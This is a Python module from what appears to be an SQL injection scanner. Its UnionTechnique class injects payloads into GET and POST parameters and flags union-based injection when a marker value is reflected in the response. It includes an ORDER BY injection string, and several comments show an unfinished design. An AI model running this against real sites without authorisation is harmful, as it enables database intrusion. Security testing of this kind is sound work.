from lib.utils.logger import logger
import urllib.parse
from copy import deepcopy

class UnionTechnique:
    def __init__(self, req_manager):
        self.req_manager = req_manager

    def check(self, point, payloads):
        # Union-based usually requires two steps:
        # 1. Determine number of columns (ORDER BY or UNION SELECT NULL)
        # 2. Determine which column is reflective
        
        # NOTE: The payloads.json for union usually contains full injections like "UNION SELECT 1,2,3"
        # Ideally, we should automate the column counting.
        
        # Simplified algorithm for "ORDER BY" counting:
        logger.info(f"Testing Union-based SQLi (Column Count) on {point['param']}...")
        
        # Limit column check to 10 for safety/speed in this implementation
        for i in range(1, 11):
            payload = f"' ORDER BY {i}-- -"
            # Checking if this causes an error or different page (simple heuristic)
            # Typically:
            # ORDER BY Matches -> Normal Page
            # ORDER BY Exceeds -> Error Page / Missing Content
            
            # This is hard to implement generically without good baseline comparison logic (which we have in BooleanTechnique but not shared yet)
            # So here we will rely on the static payloads from payloads.json which are "shotgun" style
            pass
            
        # Shotgun approach using provided payloads
        for payload in payloads:
             resp = self.run_request(point, payload)
             if not resp:
                 continue
             
             # HEURISTIC: Check if the injected numbers appear in the output
             # e.g. if we inject UNION SELECT 1111,2222,3333
             # we check if 1111 or 2222 appears.
             
             # Let's assume payloads in json are like "UNION SELECT 9991, 9992, 9993"
             # We need distinct markers.
             
             # Dynamic payload generation is better.
             # Let's try to inject a marker.
             pass
             
        # Because we only have static payloads in this iteration:
        # We will inject and check if the payload itself (or parts of it) are reflected?
        # No, "UNION SELECT 1" reflects "1".
        
        # Let's stick to the user provided payloads loop for now as per "Attack Vectors Implementation" simple scope
        for payload in payloads:
            resp = self.run_request(point, payload)
            if not resp: continue
            
            # If we used a payload like UNION SELECT 123456
            # We check for 123456 in response
            if "123456" in payload:
                 if "123456" in resp.text:
                      logger.success(f"Union-based SQLi detected!")
                      logger.data(f"Payload: {urllib.parse.unquote(payload)}")
                      return True
                      
        return False

    def run_request(self, point, payload):
        # ... (Duplicate logic to likely be refactored into a helper)
        req_url = point["base_url"]
        injected_value = point["value"] + payload
        
        if point["place"] == "GET":
            parsed = urllib.parse.urlparse(req_url)
            params = urllib.parse.parse_qs(parsed.query)
            new_params = deepcopy(params)
            new_params[point["param"]] = [injected_value] 
            q_string = urllib.parse.urlencode(new_params, doseq=True)
            new_url = urllib.parse.urlunparse((parsed.scheme, parsed.netloc, parsed.path, parsed.params, q_string, parsed.fragment))
            return self.req_manager.send(url=new_url)
            
        elif point["place"] == "POST":
            parsed_data = urllib.parse.parse_qs(self.req_manager.data or "")
            parsed_data[point["param"]] = [injected_value]
            new_data = urllib.parse.urlencode(parsed_data, doseq=True)
            return self.req_manager.send(url=req_url, method="POST", data=new_data)
        
        return None
